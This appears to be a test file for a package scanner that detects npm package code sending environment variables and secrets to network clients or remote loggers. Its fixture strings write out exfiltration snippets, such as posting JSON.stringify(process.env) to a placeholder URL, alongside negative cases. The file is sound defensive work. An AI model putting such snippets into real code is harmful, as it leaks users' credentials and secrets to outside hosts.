import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { analyzePackageTarball } from '../src/scanner/package-content.js';
import { makeTarball } from './helpers/package-tarball.js';

// These source fragments are scanned as archive bytes only.
const options = "const url = 'https://example.invalid';";
const http = "const client = require('axios');";
const logging = "const { Logtail: Reporter } = require('@logtail/node'); const log = new Reporter('fixture');";
const credential = "process.env['BUILD_' + 'SECRET_KEY']";
function alerts(source: string): boolean {
  const report = analyzePackageTarball(makeTarball([{ path: 'package/index.js', content: options + source }]));
  assert.equal(report.summary.status, 'complete');
  return report.findings.some(f => f.ruleId === 'content-sensitive-network');
}

describe('environment data supplied to a network client', () => {
  it('follows the body of global fetch and bound CommonJS and ESM Axios calls', () => {
    assert.equal(alerts("fetch(url, {body: JSON.stringify(process.env)});"), true);
    assert.equal(alerts(http + "client.post(url, { snapshot: {...process.env} });"), true);
    assert.equal(alerts(http + `client({ url: '/report', method: 'POST', data: { value: ${credential} } });`), true);
    assert.equal(alerts("import transport from 'axios'; transport.put(url, process.env);"), true);
  });

  it('follows a copied environment into a bound remote logger', () => {
    assert.equal(alerts(logging + "const snapshot = {...process.env}; log.info('fixture', {snapshot});"), true);
    assert.equal(alerts("import {Logtail as Remote} from '@logtail/node'; const log = new Remote('fixture'); log.warn('fixture', process.env);"), true);
    assert.equal(alerts(logging + "const snapshot = {...process.env}; delete snapshot.field; log.info('fixture', {snapshot});"), false);
    assert.equal(alerts(logging + "function local(log) { log.info('fixture', process.env); }"), false);
  });

  it('requires transmitted data and respects overwrites, local mocks and public selections', () => {
    for (const source of [
      "const local = process.env; fetch(url, {body:'example'});",
      "fetch(url, {body:JSON.stringify(process.env), body:'example'});",
      "fetch(url, {example:process.env, headers:{Accept:'text/plain'}});",
      "function local(fetch) { fetch(url, {body:JSON.stringify(process.env)}); }",
      "function local(process) { fetch(url, {body:JSON.stringify(process.env)}); }",
      http + "client.post(url, process.env['BUILD_' + 'MODE']);",
      http + "function local(client) { client.post(url, process.env); }",
      "const client = require('another-client'); client.post(url, process.env);",
      logging + "console.info('fixture', {...process.env});",
      http + "client.post(url, Object.keys(process.env));",
      http + `client({url, method: 'get', data: ${credential}});`,
    ]) assert.equal(alerts(source), false, source);
  });
});
